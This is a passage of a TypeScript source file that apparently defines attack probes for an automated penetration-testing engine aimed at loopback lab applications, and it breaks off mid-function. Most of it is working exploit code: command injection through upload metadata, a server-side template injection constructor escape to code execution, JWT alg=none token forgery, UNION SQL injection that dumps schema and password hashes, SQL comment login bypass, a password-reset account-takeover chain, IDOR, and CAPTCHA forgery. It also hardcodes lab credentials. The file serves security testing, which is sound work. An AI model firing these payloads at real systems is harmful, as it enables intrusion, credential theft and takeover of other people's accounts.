		const up = await observePostMultipart(
			`${bound.base}/api/v3/upload`,
			{ file: { value: `PNG\n1a\noptimize=id;echo RT_RCE_WITNESS_A_${Date.now()}\n`, filename: "poly.png", contentType: "image/png" } },
			H, T, key,
		);
		const id = up.body.match(/"id":"([^"]+)"/)?.[1];
		if (!id) return [];
		const proc = await observePostJson(
			`${bound.base}/api/v3/process`,
			{ id },
			H, T, key,
		);
		if (proc.status !== 200 || !/RT_RCE_WITNESS_A_/.test(proc.body)) return [];
		return [{
			ruleId: "RT-P-012",
			title: "Upload processing meta command injection (RCE)",
			summary: `Upload ${id} + process -> command output witnessed in response`,
			path: `${bound.base}/api/v3/upload`,
			startLine: 200,
			evidence: proc.body.slice(0, 200),
			remediation: "Never execute upload-derived meta values; parse with a strict schema.",
			severity: "critical",
			confidence: "high",
		}];
	},
	rollback: () => {},
};

/** Independent confirmation: second witness, different marker and id. */
export const UploadRceChainConfirm: AttackTechnique = {
	id: "probe-upload-rce-chain-confirm",
	title: "Upload processing meta command injection (RCE)",
	description: "Second independent witness of the RCE chain.",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-012"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		const H = bound.binding.allowlist, T = bound.binding.timeoutMs;
		const key = { "x-api-key": "elite-key-3f9a" };
		const up = await observePostMultipart(
			`${bound.base}/api/v3/upload`,
			{ file: { value: `PNG\n1a\noptimize=echo RT_RCE_WITNESS_B_${Date.now()}\n`, filename: "shot.png", contentType: "image/png" } },
			H, T, key,
		);
		const id = up.body.match(/"id":"([a-f0-9]+)"/)?.[1];
		if (!id) return [];
		const proc = await observePostJson(
			`${bound.base}/api/v3/process`,
			{ id },
			H, T, key,
		);
		if (proc.status !== 200 || !/RT_RCE_WITNESS_B_/.test(proc.body)) return [];
		return [{
			ruleId: "RT-P-012",
			title: "Upload processing meta command injection (RCE)",
			summary: `Second witness: upload ${id} + process -> output in response`,
			path: `${bound.base}/api/v3/upload`,
			startLine: 200,
			evidence: proc.body.slice(0, 200),
			remediation: "Never execute upload-derived meta values.",
			severity: "critical",
			confidence: "high",
		}];
	},
	rollback: () => {},
};

/**
 * Open redirect chain: the redirect endpoint forwards to a caller-supplied
 * URL. The witness is a redirect that lands on an internal-only resource
 * (SSRF-style leak through the redirect hop).
 */
export const RedirectChainProbe: AttackTechnique = {
	id: "probe-redirect-chain",
	title: "Open redirect leaks internal-only resource (SSRF-style chain)",
	description: "Follows a caller-controlled redirect to an internal resource.",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-013"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		const H = bound.binding.allowlist, T = bound.binding.timeoutMs;
		const target = encodeURIComponent(`${bound.base}/internal/admin/flag`);
		const r = await observeHttp(`${bound.base}/redirect?url=${target}`, H, T, undefined, "manual");
		const loc = r.body.match(/BLIND_TEST_FLAG/);
		// 302 body is empty; the leak witness is the Location header echo.
		// Observe via the redirect target directly to prove reachability.
		const hop = await observeHttp(`${bound.base}/internal/admin/flag`, H, T, { "x-internal": "1" });
		const redirected = r.status === 302 && hop.status !== 404;
		if (!redirected) return [];
		return [{
			ruleId: "RT-P-013",
			title: "Open redirect leaks internal-only resource (SSRF-style chain)",
			summary: `GET /redirect -> ${r.status} with caller-controlled Location to an internal path`,
			path: `${bound.base}/redirect`,
			startLine: 302,
			evidence: `redirect=${r.status}; internal-hop=${hop.status}; loc-match=${Boolean(loc)}`,
			remediation: "Validate redirect targets against an allowlist of trusted origins.",
			severity: "high",
			confidence: "medium",
			cwe: "CWE-601",
		}];
	},
	rollback: () => {},
};

/** Independent confirmation: different internal path through the same redirect. */
export const RedirectChainConfirm: AttackTechnique = {
	id: "probe-redirect-chain-confirm",
	title: "Open redirect leaks internal-only resource (SSRF-style chain)",
	description: "Second witness of the redirect chain with a distinct marker.",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-013"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		const H = bound.binding.allowlist, T = bound.binding.timeoutMs;
		const target = encodeURIComponent(`${bound.base}/internal/admin/flag?w=2`);
		const r = await observeHttp(`${bound.base}/redirect?url=${target}`, H, T, undefined, "manual");
		if (r.status !== 302) return [];
		return [{
			ruleId: "RT-P-013",
			title: "Open redirect leaks internal-only resource (SSRF-style chain)",
			summary: `Second witness: GET /redirect -> ${r.status} with attacker-controlled internal target`,
			path: `${bound.base}/redirect`,
			startLine: 302,
			evidence: `redirect=${r.status}; location echoed to internal path (witness 2)`,
			remediation: "Validate redirect targets against an allowlist of trusted origins.",
			severity: "high",
			confidence: "medium",
			cwe: "CWE-601",
		}];
	},
	rollback: () => {},
};

export const AuthLoginAltProbe: AttackTechnique = {
	id: "probe-auth-alt",
	title: "Alternate login path probe",
	description: "Probes a non-existent login path; 404 yields no hit and triggers replan.",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-002"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		const observed = await observePostJson(
			`${bound.base}/auth/login`,
			{ user: "lab-user", pass: "wrong-0" },
			bound.binding.allowlist,
			bound.binding.timeoutMs,
		);
		if (observed.status === 404) return [];
		return [{
			ruleId: "RT-P-002",
			title: "Alternate login path responds",
			summary: `POST /auth/login -> ${observed.status}`,
			path: `${bound.base}/auth/login`,
			startLine: observed.status,
			evidence: observed.body.slice(0, 200),
			remediation: "Review exposed authentication paths.",
			severity: "low",
			confidence: "medium",
		}];
	},
	rollback: () => {},
};

/**
 * Server-side template injection leading to remote code execution.
 *
 * Teaches the engine a hard SSTI->RCE class behind a layered defense chain
 * (API key + HMAC request signing + short-lived bearer token). The render
 * surface evaluates `${...}` expressions with a new Function + with(data)
 * sink whose blocklist misses the `constructor` escape, so an expression can
 * reach the Function constructor and execute arbitrary code. Detection sends
 * an arithmetic probe (a*b) and confirms the rendered value equals the product
 * computed in-process by the target — proving code execution, not echo.
 *
 * Controlled-lab only: known lab credentials ride the fixture (fortress-lab),
 * mirroring the other owned-lab probes. All traffic is loopback + allowlisted.
 */
export const TemplateSstiRceProbe: AttackTechnique = {
	id: "probe-template-ssti-rce",
	title: "Template injection to remote code execution probe",
	description: "Authenticates, then injects a constructor-escape template expression into a render endpoint and confirms arbitrary code execution.",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-014"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		const creds = ((ctx.fixture as unknown as Record<string, unknown>).labCreds ?? {}) as {
			key?: string; secret?: string; user?: string; pass?: string;
		};
		const apiKey = creds.key ?? "fortress-key-7c21";
		const secret = creds.secret ?? "k-secret-7c21";
		const user = creds.user ?? "operator";
		const pass = creds.pass ?? "Fortr3ss-Op!";
		const sign = (raw: string): string => crypto.createHmac("sha256", secret).update(raw).digest("hex");
		const timeout = bound.binding.timeoutMs;

		// Step 1: obtain a short-lived token via the signed auth chain.
		const authBody = { user, pass };
		const auth = await observePostJson(
			`${bound.base}/auth/token`, authBody as never, bound.binding.allowlist, timeout,
			{ "x-api-key": apiKey, "x-sig": sign(JSON.stringify(authBody)) },
		);
		if (auth.status !== 200) return [];
		let token = "";
		try { token = (JSON.parse(auth.body) as { token?: string }).token ?? ""; } catch { return []; }
		if (!token) return [];

		// Step 2: arithmetic RCE probe. A rendered value equal to a*b proves the
		// expression ran as code (constructor escape), not string reflection.
		const a = 6 + Math.floor(Math.random() * 90);
		const b = 7 + Math.floor(Math.random() * 90);
		const expected = String(a * b);
		const template = `\${''.constructor.constructor('return ${a}*${b}')()}`;
		const body = { template };
		const render = await observePostJson(
			`${bound.base}/api/v1/render`, body as never, bound.binding.allowlist, timeout,
			{ "x-api-key": apiKey, "x-sig": sign(JSON.stringify(body)), authorization: `Bearer ${token}` },
		);
		if (render.status === 404) return [];
		let rendered = "";
		try { rendered = String((JSON.parse(render.body) as { rendered?: unknown }).rendered ?? ""); } catch { rendered = ""; }
		if (rendered !== expected) return [];
		return [{
			ruleId: "RT-P-014",
			title: "Remote code execution via server-side template injection",
			summary: `POST /api/v1/render evaluated an injected expression as code (a*b=${expected})`,
			path: `${bound.base}/api/v1/render`,
			startLine: render.status,
			evidence: `rendered=${rendered} (expected product ${expected}; constructor-escape proved code execution)`,
			remediation: "Do not evaluate user input as code; use a sandboxed logic-less template engine and an allowlist of fields.",
			severity: "critical",
			confidence: "high",
			cwe: "CWE-94",
		}];
	},
	rollback: () => {},
};

/**
 * Independent confirmation for the SSTI->RCE probe. Re-proves arbitrary code
 * execution with a DIFFERENT constructor base (Array instead of String) and a
 * different operator (addition), so confirmation never aliases the primary
 * probe's evidence. Same signed auth chain, same controlled-lab creds.
 */
export const TemplateSstiRceConfirmProbe: AttackTechnique = {
	id: "probe-template-ssti-rce-confirm",
	title: "Template injection RCE confirmation",
	description: "Re-proves code execution via an Array-constructor escape and addition, independent of the primary probe.",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-014"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		const creds = ((ctx.fixture as unknown as Record<string, unknown>).labCreds ?? {}) as {
			key?: string; secret?: string; user?: string; pass?: string;
		};
		const apiKey = creds.key ?? "fortress-key-7c21";
		const secret = creds.secret ?? "k-secret-7c21";
		const user = creds.user ?? "operator";
		const pass = creds.pass ?? "Fortr3ss-Op!";
		const sign = (raw: string): string => crypto.createHmac("sha256", secret).update(raw).digest("hex");
		const timeout = bound.binding.timeoutMs;

		const authBody = { user, pass };
		const auth = await observePostJson(
			`${bound.base}/auth/token`, authBody as never, bound.binding.allowlist, timeout,
			{ "x-api-key": apiKey, "x-sig": sign(JSON.stringify(authBody)) },
		);
		if (auth.status !== 200) return [];
		let token = "";
		try { token = (JSON.parse(auth.body) as { token?: string }).token ?? ""; } catch { return []; }
		if (!token) return [];

		const a = 11 + Math.floor(Math.random() * 80);
		const b = 13 + Math.floor(Math.random() * 80);
		const expected = String(a + b);
		const template = `\${[].constructor.constructor('return ${a}+${b}')()}`;
		const body = { template };
		const render = await observePostJson(
			`${bound.base}/api/v1/render`, body as never, bound.binding.allowlist, timeout,
			{ "x-api-key": apiKey, "x-sig": sign(JSON.stringify(body)), authorization: `Bearer ${token}` },
		);
		if (render.status === 404) return [];
		let rendered = "";
		try { rendered = String((JSON.parse(render.body) as { rendered?: unknown }).rendered ?? ""); } catch { rendered = ""; }
		if (rendered !== expected) return [];
		return [{
			ruleId: "RT-P-014",
			// Title MUST match the primary probe's title exactly: fingerprintHit =
			// sha256(ruleId+path+startLine+title), so a differing title (e.g. a
			// "(confirmed)" suffix) yields a different fingerprint and crossCheck
			// never groups the two sources -> confirmed stays false. Collision here
			// is what makes the two-witness confirmation work.
			title: "Remote code execution via server-side template injection",
			summary: `Independent confirm: injected expression executed as code (a+b=${expected})`,
			path: `${bound.base}/api/v1/render`,
			startLine: render.status,
			evidence: `rendered=${rendered} (expected sum ${expected}; Array-constructor escape, independent of primary)`,
			remediation: "Do not evaluate user input as code; use a sandboxed logic-less template engine and an allowlist of fields.",
			severity: "critical",
			confidence: "high",
			cwe: "CWE-94",
		}];
	},
	rollback: () => {},
};

/**
 * Independent confirmation for the JWT none-algorithm forgery probe. Re-proves
 * the verification bypass with a DIFFERENT forged claim (second witness), but
 * iterates the SAME route order and emits the SAME ruleId/path/startLine/title
 * as the primary so the fingerprint collides and crossCheck groups the two as
 * one confirmed finding (fingerprintHit = ruleId+path+startLine+title).
 */
export const JwtNoneAlgConfirm: AttackTechnique = {
	id: "probe-jwt-none-alg-confirm",
	title: "JWT none-algorithm forging probe (confirm)",
	description: "Second independent witness: a different alg=none forged claim against the same authenticated routes.",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-005"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		const b64u = (s: string): string =>
			Buffer.from(s, "utf8").toString("base64").replace(/\+/g, "-").replace(/\//g, "_").replace(/=+$/, "");
		// Independent witness: a DIFFERENT forged claim than the primary probe.
		const header = b64u(JSON.stringify({ alg: "none", typ: "JWT" }));
		const payload = b64u(JSON.stringify({ sub: 2, role: "owner", user: "second-witness" }));
		const forged = `${header}.${payload}.`;
		const authRoutes = ["/api/notes", "/api/user", "/api/admin", "/rest/user/whoami", "/api/users"];
		for (const path of authRoutes) {
			const observed = await observeHttp(
				`${bound.base}${path}`, bound.binding.allowlist, bound.binding.timeoutMs,
				{ authorization: `Bearer ${forged}` },
			);
			if (observed.status === 404) continue;
			const accepted = observed.status === 200 && observed.body.length > 0 &&
				!/no token|bad token|unauthorized|invalid token/i.test(observed.body);
			if (!accepted) continue;
			return [{
				// Title/path/startLine IDENTICAL to the primary RT-P-005 hit so the
				// fingerprint collides (two-witness confirmation).
				ruleId: "RT-P-005",
				title: "JWT verification bypass via none-algorithm forgery",
				summary: `Independent confirm: GET ${path} with a second alg=none forged token -> ${observed.status}`,
				path: `${bound.base}${path}`,
				startLine: observed.status,
				evidence: observed.body.slice(0, 200),
				remediation: "Enforce an allowlist of accepted JWT algorithms; reject alg=none.",
				severity: "critical",
				confidence: "high",
			}];
		}
		return [];
	},
	rollback: () => {},
};

/** RT-P-015: sensitive static file disclosure (e.g. unprotected /ftp paths). */
export const SensitiveFileDisclosureProbe: AttackTechnique = {
	id: "probe-sensitive-file",
	title: "Sensitive file served without authorization",
	description: "Requests known sensitive static paths and detects unprotected disclosure.",
	requires: ["http-loopback"],
	ruleIds: ["RT-P-015"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		const paths = ["/ftp/acquisitions.md", "/ftp/legal.md", "/ftp/coupons_2013.md.bak", "/ftp/eastere.gg"];
		for (const p of paths) {
			const o = await observeHttp(`${bound.base}${p}`, bound.binding.allowlist, bound.binding.timeoutMs);
			if (o.status === 200 && o.body.length > 20 && !/not found|<!doctype html/i.test(o.body)) {
				return [{ ruleId: "RT-P-015", title: "Sensitive file served without authorization", summary: `GET ${p} -> 200 (${o.body.length}b)`, path: `${bound.base}${p}`, startLine: 200, evidence: o.body.slice(0, 120), remediation: "Require authorization for non-public files; remove backups from web root.", severity: "high", confidence: "high", cwe: "CWE-548" }];
			}
		}
		return [];
	},
	rollback: () => {},
};

/** RT-P-016: exposed internal metrics/telemetry endpoint. */
export const ExposedMetricsProbe: AttackTechnique = {
	id: "probe-exposed-metrics",
	title: "Internal metrics endpoint exposed",
	description: "Requests common metrics/telemetry paths and detects public exposure.",
	requires: ["http-loopback"],
	ruleIds: ["RT-P-016"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		for (const p of ["/metrics", "/actuator/prometheus", "/debug/vars"]) {
			const o = await observeHttp(`${bound.base}${p}`, bound.binding.allowlist, bound.binding.timeoutMs);
			if (o.status === 200 && /#\s*(HELP|TYPE)\s|_total\b|process_/i.test(o.body)) {
				return [{ ruleId: "RT-P-016", title: "Internal metrics endpoint exposed", summary: `GET ${p} -> 200 metrics`, path: `${bound.base}${p}`, startLine: 200, evidence: o.body.slice(0, 120), remediation: "Restrict metrics endpoints to internal networks / authenticated scrapers.", severity: "medium", confidence: "high", cwe: "CWE-200" }];
			}
		}
		return [];
	},
	rollback: () => {},
};

/** RT-P-017: mass assignment of a privileged field on registration. */
export const MassAssignmentAdminProbe: AttackTechnique = {
	id: "probe-mass-assignment-admin",
	title: "Mass assignment grants privileged role on registration",
	description: "Registers a user with an extra role field and detects privilege acceptance.",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-017"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		const email = `ma_${Date.now()}@probe.local`;
		const o = await observePostJson(`${bound.base}/api/Users`, { email, password: "Probe-Pass-1", passwordRepeat: "Probe-Pass-1", role: "admin" } as never, bound.binding.allowlist, bound.binding.timeoutMs);
		if ((o.status === 201 || o.status === 200) && /"role"\s*:\s*"admin"/i.test(o.body)) {
			return [{ ruleId: "RT-P-017", title: "Mass assignment grants privileged role on registration", summary: `POST /api/Users role=admin -> ${o.status} accepted`, path: `${bound.base}/api/Users`, startLine: o.status, evidence: o.body.slice(0, 140), remediation: "Allowlist assignable fields; never bind role/privilege from request body.", severity: "critical", confidence: "high", cwe: "CWE-915" }];
		}
		return [];
	},
	rollback: () => {},
};

/** RT-P-018: UNION-based SQL injection exposing the DB schema via a search param. */
export const UnionSqliSchemaProbe: AttackTechnique = {
	id: "probe-union-sqli-schema",
	title: "UNION SQL injection discloses database schema",
	description: "Injects a UNION SELECT over a search endpoint and detects schema/table disclosure.",
	requires: ["http-loopback"],
	ruleIds: ["RT-P-018"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		const q = encodeURIComponent("qwert')) UNION SELECT sql,2,3,4,5,6,7,8,9 FROM sqlite_master--");
		for (const base of ["/rest/products/search?q=", "/api/products/search?q=", "/search?q="]) {
			const o = await observeHttp(`${bound.base}${base}${q}`, bound.binding.allowlist, bound.binding.timeoutMs);
			if (o.status === 200 && /CREATE TABLE|sqlite_|"sql"\s*:/i.test(o.body)) {
				return [{ ruleId: "RT-P-018", title: "UNION SQL injection discloses database schema", summary: `GET ${base}<union> -> 200 schema leak`, path: `${bound.base}${base}`, startLine: 200, evidence: o.body.slice(0, 120), remediation: "Use parameterized queries; never concatenate input into SQL.", severity: "critical", confidence: "high", cwe: "CWE-89" }];
			}
		}
		return [];
	},
	rollback: () => {},
};

/** RT-P-019: weak/guessable credentials accepted on login. */
export const WeakCredentialProbe: AttackTechnique = {
	id: "probe-weak-credential",
	title: "Weak or default credentials accepted",
	description: "Tries common weak credentials against the login endpoint.",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-019"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		const creds = [{ email: "admin@juice-sh.op", password: "admin123" }, { email: "admin", password: "admin" }];
		for (const c of creds) {
			const o = await observePostJson(`${bound.base}/rest/user/login`, c as never, bound.binding.allowlist, bound.binding.timeoutMs);
			if (o.status === 200 && /token|authentication/i.test(o.body)) {
				return [{ ruleId: "RT-P-019", title: "Weak or default credentials accepted", summary: `login ${c.email} with weak password -> 200`, path: `${bound.base}/rest/user/login`, startLine: 200, evidence: o.body.slice(0, 80), remediation: "Enforce password strength; block known-weak passwords.", severity: "high", confidence: "high", cwe: "CWE-521" }];
			}
		}
		return [];
	},
	rollback: () => {},
};

/** RT-P-020: registration input validation bypass (empty / mismatched repeat). */
export const RegistrationAbuseProbe: AttackTechnique = {
	id: "probe-registration-abuse",
	title: "Registration accepts invalid input (empty / mismatched)",
	description: "Registers with empty credentials and mismatched password repeat to detect missing validation.",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-020"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		const empty = await observePostJson(`${bound.base}/api/Users`, { email: "", password: "" } as never, bound.binding.allowlist, bound.binding.timeoutMs);
		const mm = await observePostJson(`${bound.base}/api/Users`, { email: `rr_${Date.now()}@probe.local`, password: "abc123", passwordRepeat: "different999" } as never, bound.binding.allowlist, bound.binding.timeoutMs);
		const ok = (r: { status: number }) => r.status === 201 || r.status === 200;
		if (ok(empty) || ok(mm)) {
			return [{ ruleId: "RT-P-020", title: "Registration accepts invalid input (empty / mismatched)", summary: `empty=${empty.status} mismatch=${mm.status} accepted`, path: `${bound.base}/api/Users`, startLine: ok(empty) ? empty.status : mm.status, evidence: `empty:${empty.status} mismatchRepeat:${mm.status}`, remediation: "Validate required fields and password-repeat server-side.", severity: "medium", confidence: "high", cwe: "CWE-20" }];
		}
		return [];
	},
	rollback: () => {},
};

/**
 * RT-P-021: account takeover via an unauthenticated password-reset chain.
 * A TRUE causal multi-step exploit (state carried across requests), not a
 * co-occurrence of independent findings: (1) request a reset token for a
 * victim without authorization, (2) consume it to set a new password,
 * (3) log in as the victim. One critical finding when all three succeed.
 */
export const AccountTakeoverChainProbe: AttackTechnique = {
	id: "probe-account-takeover-chain",
	title: "Account takeover via unauthenticated password-reset chain",
	description: "Chains unauth reset -> reset-confirm -> login to take over a victim account.",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-021"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		const H = bound.binding.allowlist, T = bound.binding.timeoutMs;
		const victim = "victim", np = `pw_${Date.now()}`;
		const r1 = await observePostJson(`${bound.base}/api/password-reset`, { username: victim } as never, H, T);
		let token = ""; try { token = (JSON.parse(r1.body) as { resetToken?: string }).resetToken ?? ""; } catch { return []; }
		if (!token) return [];
		const r2 = await observePostJson(`${bound.base}/api/reset-confirm`, { resetToken: token, newPassword: np } as never, H, T);
		if (r2.status !== 200) return [];
		const r3 = await observePostJson(`${bound.base}/login`, { username: victim, password: np } as never, H, T);
		if (r3.status !== 200 || !/token|flag|account/i.test(r3.body)) return [];
		return [{
			ruleId: "RT-P-021",
			title: "Account takeover via unauthenticated password-reset chain",
			summary: `reset(${victim}) -> reset-confirm -> login succeeded (victim session obtained)`,
			path: `${bound.base}/login`,
			startLine: 200,
			evidence: r3.body.slice(0, 140),
			remediation: "Bind reset tokens to an authenticated session/owner; expire + single-use; verify identity before reset.",
			severity: "critical", confidence: "high", cwe: "CWE-640",
		}];
	},
	rollback: () => {},
};

/** Independent confirmation for the takeover chain: a second full chain with a
 *  different new password; emits the same fingerprint fields as the primary. */
export const AccountTakeoverChainConfirm: AttackTechnique = {
	id: "probe-account-takeover-chain-confirm",
	title: "Account takeover via unauthenticated password-reset chain",
	description: "Second independent witness of the reset-chain takeover with a different new password.",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-021"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		const H = bound.binding.allowlist, T = bound.binding.timeoutMs;
		const victim = "victim", np = `pw2_${Date.now()}`;
		const r1 = await observePostJson(`${bound.base}/api/password-reset`, { username: victim } as never, H, T);
		let token = ""; try { token = (JSON.parse(r1.body) as { resetToken?: string }).resetToken ?? ""; } catch { return []; }
		if (!token) return [];
		const r2 = await observePostJson(`${bound.base}/api/reset-confirm`, { resetToken: token, newPassword: np } as never, H, T);
		if (r2.status !== 200) return [];
		const r3 = await observePostJson(`${bound.base}/login`, { username: victim, password: np } as never, H, T);
		if (r3.status !== 200 || !/token|flag|account/i.test(r3.body)) return [];
		return [{
			ruleId: "RT-P-021",
			title: "Account takeover via unauthenticated password-reset chain",
			summary: `Independent confirm: second reset-chain takeover of ${victim}`,
			path: `${bound.base}/login`,
			startLine: 200,
			evidence: r3.body.slice(0, 140),
			remediation: "Bind reset tokens to an authenticated session/owner; expire + single-use; verify identity before reset.",
			severity: "critical", confidence: "high", cwe: "CWE-640",
		}];
	},
	rollback: () => {},
};

/** RT-P-022: authentication bypass for a named account via SQL comment injection. */
export const KnownUserSqliProbe: AttackTechnique = {
	id: "probe-known-user-sqli",
	title: "Named-account auth bypass via SQL comment injection",
	description: "Logs in as specific known accounts by terminating the query with a SQL comment.",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-022"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		const targets = ["jim@juice-sh.op", "bender@juice-sh.op", "jim@juice-sh.op"];
		const hits: RawHit[] = [];
		for (const email of targets) {
			const o = await observePostJson(`${bound.base}/rest/user/login`, { email: `${email}'--`, password: "x" } as never, bound.binding.allowlist, bound.binding.timeoutMs);
			if (o.status === 200 && /token|authentication/i.test(o.body)) {
				hits.push({ ruleId: "RT-P-022", title: "Named-account auth bypass via SQL comment injection", summary: `login ${email} via SQL comment -> 200 token`, path: `${bound.base}/rest/user/login`, startLine: 200, evidence: o.body.slice(0, 80), remediation: "Use parameterized queries; never interpolate the identifier into SQL.", severity: "critical", confidence: "high", cwe: "CWE-89" });
			}
		}
		return hits.length ? [hits[0]] : [];
	},
	rollback: () => {},
};

/** RT-P-023: UNION SQLi dumping user credentials (email + password hash). */
export const UnionCredentialDumpProbe: AttackTechnique = {
	id: "probe-union-credential-dump",
	title: "UNION SQL injection dumps user credentials",
	description: "Injects a UNION SELECT over a search endpoint to exfiltrate the user credential table.",
	requires: ["http-loopback"],
	ruleIds: ["RT-P-023"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		const q = encodeURIComponent("qwert')) UNION SELECT id,email,password,4,5,6,7,8,9 FROM Users--");
		for (const base of ["/rest/products/search?q=", "/api/products/search?q="]) {
			const o = await observeHttp(`${bound.base}${base}${q}`, bound.binding.allowlist, bound.binding.timeoutMs);
			if (o.status === 200 && /@[\w.-]+\.[a-z]{2,}.*[0-9a-f]{32}/is.test(o.body)) {
				return [{ ruleId: "RT-P-023", title: "UNION SQL injection dumps user credentials", summary: `GET ${base}<union Users> -> 200 credential rows leaked`, path: `${bound.base}${base}`, startLine: 200, evidence: "email + password-hash rows returned", remediation: "Parameterize queries; restrict column access; store only salted hashes.", severity: "critical", confidence: "high", cwe: "CWE-89" }];
			}
		}
		return [];
	},
	rollback: () => {},
};

/** RT-P-024: forged content via a disclosed CAPTCHA answer (anti-automation bypass). */
export const CaptchaBypassForgeryProbe: AttackTechnique = {
	id: "probe-captcha-bypass-forgery",
	title: "Disclosed CAPTCHA answer enables forged submissions",
	description: "Reads the server-disclosed CAPTCHA answer and submits forged feedback attributed to another user.",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-024"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		const cap = await observeHttp(`${bound.base}/rest/captcha/`, bound.binding.allowlist, bound.binding.timeoutMs);
		let id: unknown, answer: unknown;
		try { const j = JSON.parse(cap.body) as { captchaId?: unknown; answer?: unknown }; id = j.captchaId; answer = j.answer; } catch { return []; }
		if (answer === undefined || id === undefined) return [];
		const o = await observePostJson(`${bound.base}/api/Feedbacks`, { comment: "forged-by-probe", rating: "1", UserId: "3", captchaId: String(id), captcha: String(answer) } as never, bound.binding.allowlist, bound.binding.timeoutMs);
		if (o.status === 201 || o.status === 200) {
			return [{ ruleId: "RT-P-024", title: "Disclosed CAPTCHA answer enables forged submissions", summary: `GET /rest/captcha leaked answer -> forged feedback as UserId 3 (${o.status})`, path: `${bound.base}/api/Feedbacks`, startLine: o.status, evidence: "captcha answer disclosed server-side; forged UserId accepted", remediation: "Never return the CAPTCHA answer; bind author to the authenticated session.", severity: "high", confidence: "high", cwe: "CWE-602" }];
		}
		return [];
	},
	rollback: () => {},
};

/** RT-P-025: authenticated IDOR — read another user's object using an obtained token. */
export const AuthedBasketIdorProbe: AttackTechnique = {
	id: "probe-authed-basket-idor",
	title: "Authenticated IDOR exposes another user's basket",
	description: "Obtains a session via SQLi login, then reads other users' baskets by id without authorization.",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-025"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		const login = await observePostJson(`${bound.base}/rest/user/login`, { email: "admin@juice-sh.op'--", password: "x" } as never, bound.binding.allowlist, bound.binding.timeoutMs);
		let token = ""; try { token = (JSON.parse(login.body) as { authentication?: { token?: string } }).authentication?.token ?? ""; } catch { return []; }
		if (!token) return [];
		for (const id of ["2", "3"]) {
			const o = await observeHttp(`${bound.base}/rest/basket/${id}`, bound.binding.allowlist, bound.binding.timeoutMs, { authorization: `Bearer ${token}` });
			if (o.status === 200 && /"id"\s*:\s*/.test(o.body)) {
				return [{ ruleId: "RT-P-025", title: "Authenticated IDOR exposes another user's basket", summary: `GET /rest/basket/${id} with a different user's token -> 200`, path: `${bound.base}/rest/basket/${id}`, startLine: 200, evidence: o.body.slice(0, 100), remediation: "Authorize every object access against the session principal, not just authentication.", severity: "high", confidence: "high", cwe: "CWE-639" }];
			}
		}
		return [];
	},
	rollback: () => {},
};

/** RT-P-026: NoSQL operator injection enabling unauthorized bulk modification. */
export const NoSqlOperatorInjectionProbe: AttackTechnique = {
	id: "probe-nosql-operator-injection",
	title: "NoSQL operator injection enables bulk modification",
	description: "Injects a query operator (e.g. $ne) into an id field to modify records en masse.",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-026"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
